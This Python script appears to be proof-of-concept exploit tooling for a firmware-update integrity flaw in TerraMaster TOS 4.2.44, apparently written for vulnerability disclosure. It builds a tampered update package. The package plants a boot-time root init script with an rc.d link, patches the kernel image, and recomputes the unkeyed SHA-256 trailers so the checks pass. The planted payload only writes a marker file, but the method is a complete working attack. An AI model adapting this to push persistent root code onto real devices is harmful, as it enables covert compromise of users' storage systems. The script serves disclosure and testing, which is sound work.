#!/usr/bin/env python3
"""B15-02 PoC material builder (host side, stdlib only).

Creates, from the GENUINE TerraMaster TOS 4.2.44 update package:
  <out>/pkg/            a tampered update package = genuine control files
                        + one attacker-planted boot script
                        + one attacker-modified kernel image with a
                          self-recomputed SHA-256 trailer
  <out>/img/fw_tampered.img         kernel partition patched, trailer left stale
  <out>/img/fw_tampered_rehash.img  kernel partition patched, SHA-256 trailers recomputed
Nothing here uses a vendor key: the "signature" is just sha256(payload).
"""
import hashlib, os, shutil, sys

rootfs, out = sys.argv[1], sys.argv[2]
K = 1024
KERNEL = (1792 * K, (1792 + 7680) * K)      # offsets from lib/upgrade/platform.sh
MARK_OFF = KERNEL[0] + 32768                # inside the kernel partition payload
MARK = b'B15-02-POOC'[:10]                  # 10-byte ASCII marker
MARK = b'B15-02POC\x00\x00'                 # 12 bytes, NUL terminated

pkg = os.path.join(out, 'pkg')
img = os.path.join(out, 'img')
for d in (os.path.join(pkg, 'etc', 'init.d'), os.path.join(pkg, 'tmp'),
          os.path.join(pkg, 'usr', 'www'), os.path.join(pkg, 'bin'),
          os.path.join(pkg, 'lib', 'upgrade'), os.path.join(pkg, 'sbin'), img):
    os.makedirs(d, exist_ok=True)

# 1) genuine control files (untouched)
for f in ('install', 'version', 'low_version', 'kernel_version', 'check_list', 'kill_list',
          'stop_service_list', 'remove_list', 'readme'):
    shutil.copy2(os.path.join(rootfs, f), os.path.join(pkg, f))
# a few genuine payload files, as in the official package
for f in ('usr/www/version', 'bin/up.sh', 'lib/upgrade/platform.sh', 'sbin/sysupgrade',
          'root/.kernel'):
    dst = os.path.join(pkg, f)
    os.makedirs(os.path.dirname(dst), exist_ok=True)
    shutil.copy2(os.path.join(rootfs, f), dst)

# 2) attacker-planted file (NOT vendor code): runs as root at every boot via procd rc.d
poc = """#!/bin/sh /etc/rc.common
# Planted by the B15-02 proof-of-concept. This file is NOT part of the vendor image.
# It is a normal OpenWrt/TOS init script: procd runs it as root at every boot.
START=99
start() {
	echo "B15-02 PoC: attacker code ran as root" > /tmp/b1502_pwned.txt
}
"""
with open(os.path.join(pkg, 'etc', 'init.d', 'S99b1502poc'), 'w') as fh:
    fh.write(poc)
os.chmod(os.path.join(pkg, 'etc', 'init.d', 'S99b1502poc'), 0o755)
# the rc.d link that `/etc/init.d/S99b1502poc enable` would create (etc/rc.common line 54):
# procd runs every /etc/rc.d/S* link at boot, so the planted script is "enabled" by the package itself
os.makedirs(os.path.join(pkg, 'etc', 'rc.d'), exist_ok=True)
os.symlink('../init.d/S99b1502poc', os.path.join(pkg, 'etc', 'rc.d', 'S99b1502poc'))

# 3) attacker-modified kernel image
genuine = open(os.path.join(rootfs, 'tmp', 'firmware_1g.img'), 'rb').read()
size = len(genuine)
assert size == 15104 * K + 32

def sha(b):
    return hashlib.sha256(b).digest()

def check(buf):
    okw = buf[-32:] == sha(buf[:-32])
    part = buf[KERNEL[0]:KERNEL[1]]
    okk = part[-32:] == sha(part[:-32])
    return okw, okk

print('genuine image          size=%d whole-sha256-ok=%s kernel-partition-sha256-ok=%s' % ((size,) + check(genuine)))

tam = bytearray(genuine)
tam[MARK_OFF:MARK_OFF + len(MARK)] = MARK
tam = bytes(tam)
open(os.path.join(img, 'fw_tampered.img'), 'wb').write(tam)
print('fw_tampered.img        (kernel byte %d patched, trailer NOT recomputed) whole-ok=%s kernel-ok=%s' % ((MARK_OFF,) + check(tam)))

reh = bytearray(tam)
reh[KERNEL[1] - 32:KERNEL[1]] = sha(reh[KERNEL[0]:KERNEL[1] - 32])   # per-partition trailer (platform_check_burn_image)
reh[-32:] = sha(reh[:-32])                                              # whole-image trailer (platform_check_image)
reh = bytes(reh)
open(os.path.join(img, 'fw_tampered_rehash.img'), 'wb').write(reh)
shutil.copy2(os.path.join(img, 'fw_tampered_rehash.img'), os.path.join(pkg, 'tmp', 'firmware_1g.img'))
print('fw_tampered_rehash.img (kernel patched, both trailers recomputed by the PoC) whole-ok=%s kernel-ok=%s' % check(reh))
print('  differs from genuine image at %d byte(s); marker at offset %d: %r' % (
    sum(a != b for a, b in zip(genuine, reh)), MARK_OFF, reh[MARK_OFF:MARK_OFF + 12]))
for n, b in (('genuine', genuine), ('tampered_rehash', reh)):
    print('  sha256(%-15s)=%s' % (n, hashlib.sha256(b).hexdigest()))
